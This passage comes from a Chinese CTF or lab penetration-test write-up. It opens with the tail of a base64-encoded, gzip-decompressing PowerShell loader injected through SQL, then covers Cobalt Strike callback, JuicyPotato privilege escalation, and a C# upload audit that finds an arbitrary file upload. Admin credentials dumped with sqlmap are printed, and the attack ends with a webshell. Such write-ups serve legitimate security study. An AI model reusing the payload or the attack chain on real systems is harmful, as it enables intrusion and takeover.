FEAQQBBACIAKQApADsASQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBTAHQAcgBlAGEAbQBSAGUAYQBkAGUAcgAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ALgBHAHoAaQBwAFMAdAByAGUAYQBtACgAJABzACwAWwBJAE8ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ALgBDAG8AbQBwAHIAZQBzAHMAaQBvAG4ATQBvAGQAZQBdADoAOgBEAGUAYwBvAG0AcAByAGUAcwBzACkAKQApAC4AUgBlAGEAZABUAG8ARQBuAGQAKAApADsA';--
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209586.png)

​

CS 上线后 JuicyPotato提权一把梭哈

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209945.png)

​

其实在测试的过程当中是发现了如下报错提示的

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209679.png)

​

但在该windows下并没有发现`C:\inetpub`​ 这个目录，所以想到其实是站库分离的点，现阶段是拿下了数据库的服务器，但是第二个flag大概率是在web服务器上，所以还是得从后台入手，那么在此去审计下源码中的上传点

‍

#### 文件上传

‍

有两个点存在上传，一个上传是这个强后缀(直接看aspx发现有两个upload然后最后都是走了`helpdesk.m.ajax`​这里)

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209907.png)

​

另一个就是个白名单

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209067.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209396.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209657.png)

​

```c#
string filename = Path.GetFileName(this.f.PostedFile.FileName);
string ext = Path.GetExtension(this.f.FileName).ToLower();
if (!Helper.ReadConfigValue(Helper.ReadConfigXml("~/app_data/allow_ext.xml"), "allow_ext").ToString().Contains(ext))
		{
			Helper.Result(this, "禁止上传" + ext + "类型的文件");
			return;
		}
```

跟进`GetExtension`​方法，发现是取了最后一个`.`​来进行获取后缀并且并做了一些空的处理，以及特殊关键字的处理

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209822.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209993.png)

​

所以没辙

这是我当时审计的思路，但是后续看了下wp才发现我竟然漏看了关于`cs`​层的代码(后悔莫及)，因为我单纯去看了`dll`​这个思路其实是不对的，因为有可能`cs`​文件上的处理我直接调用了系统层的代码，那么我直接在项目的`dll`​下直接搜索`upload`​找到的方法是不全的，什么意思呢，首先先从项目的`cs`​文件中找到以下代码

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209163.png)

​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209390.png)

​

确实看了upload2 upload1 但是却漏看了 UserImportData.cs

查阅一下可以发现 代码逻辑直接写在了cs文件中，这也就是为什么在dll反编译结果里头并没有搜索到的原因

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209578.png)

​

所以发现是直接进行后缀名的获取然后任意文件上传到`temp`​目录下的，那么直接连接shell即可，但是发现这是后台的，所以需要用到刚才的sql的点使用sqlmap去跑一下账号密码(我当时没跑出来 ，太多人跑了卡死了真的)

```xml
查询book库users_users表内的账户和密码字段
[*] 6ECE4FD51BC113942692637D9D4B860E    $HEX[310031003100]
[*] EFA1DA2B0FDF866CB9A9A989DAB45127  QAZwsx123@
```

用户名admin密码QAZwsx123@进入后台

然后上webshell后gsl直接烂土豆提权或者上CS提权都可以

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402011209864.png)

​

‍
